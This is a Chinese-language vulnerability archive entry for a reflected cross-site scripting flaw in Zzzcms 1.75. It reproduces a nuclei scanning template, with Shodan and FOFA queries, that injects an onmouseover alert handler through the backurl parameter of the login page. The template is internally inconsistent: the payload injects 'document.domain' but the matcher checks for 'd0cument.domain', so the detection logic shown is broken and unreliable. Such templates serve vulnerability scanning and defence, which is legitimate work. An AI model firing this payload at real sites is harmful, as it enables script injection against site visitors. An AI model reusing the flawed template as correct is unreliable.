---
title: 'zzzcms-xss: Zzzcms 1.75 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: zzzcms
product: Zzzcms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zzzcms/zzzcms-xss.yaml
biupoc_url: https://poc.biu.life/ti/yY9OXoxPRL7fsX6RDzAhFVtSx8WNq64-UfSph30bbAmG3ZZ3olHsrxVEWkVRFy1lqNk0dpf0kLxdAe73SGvOzUnB
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zzzcms/zzzcms-xss.yaml
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Zzzcms/Zzzcms%201.75%20xss%E6%BC%8F%E6%B4%9E/
- https://s4e.io/tools/zzzcms-cross-site-scripting
- https://feedly.com/cve/vendors/zzzcms
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/Zzzcms/Zzzcms%201.75%20xss%E6%BC%8F%E6%B4%9E/Zzzcms%201.75%20xss%E6%BC%8F%E6%B4%9E.md
- https://vip.bdziyi.com/6700/
- https://www.getmonero.us/down/www.0-sec.org/0day/Zzzcms/2.html
- https://stack.watch/product/zzzcms/
---

# zzzcms-xss: Zzzcms 1.75 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yY9OXoxPRL7fsX6RDzAhFVtSx8WNq64-UfSph30bbAmG3ZZ3olHsrxVEWkVRFy1lqNk0dpf0kLxdAe73SGvOzUnB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Zzzcms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ZzzCMS ( A Lightweight ASP.NET content management system ) is vulnerable to XSS( Cross-Site Scripting ).

## PoC

```yaml
id: zzzcms-xss

info:
  name: Zzzcms 1.75 - Cross-Site Scripting
  author: ritikchaddha
  severity: medium
  description: ZzzCMS ( A Lightweight ASP.NET content management system ) is vulnerable to XSS( Cross-Site Scripting ).
  reference:
    - https://github.com/Ares-X/VulWiki/blob/master/Web%E5%AE%89%E5%85%A8/Zzzcms/Zzzcms%201.75%20xss%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:zzzcms:zzzcms:*:*:*:*:*:*:*:*
    cwe-id: CWE-79,CWE-83
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"ZzzCMS"
    fofa-query: title="ZzzCMS"
    product: zzzcms
    vendor: zzzcms
  tags: zzzcms,xss,vuln

http:
  - raw:
      - |
        GET /plugins/template/login.php?backurl=1%20onmouseover%3dalert(/document.domain/)%20y%3d HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'onmouseover=alert(/d0cument.domain/) y=&act'
          - 'document.write("'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a636f5485e6bc6e15368fed96b2b3aebfd4e19ddc500840aeb0fc4c3b139576102202e31ec8c5a7c694ffdb8c697da75d52da6b80f2a7ee307b7471b4ff626d46d6e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zzzcms-xss-zzzcms-1-75-cross-site-scripting.yaml`](../../pocs/2025/2025_zzzcms-xss-zzzcms-1-75-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zzzcms/zzzcms-xss.yaml
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Zzzcms/Zzzcms%201.75%20xss%E6%BC%8F%E6%B4%9E/
- https://s4e.io/tools/zzzcms-cross-site-scripting
- https://feedly.com/cve/vendors/zzzcms
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/Zzzcms/Zzzcms%201.75%20xss%E6%BC%8F%E6%B4%9E/Zzzcms%201.75%20xss%E6%BC%8F%E6%B4%9E.md
- https://vip.bdziyi.com/6700/
- https://www.getmonero.us/down/www.0-sec.org/0day/Zzzcms/2.html
- https://stack.watch/product/zzzcms/
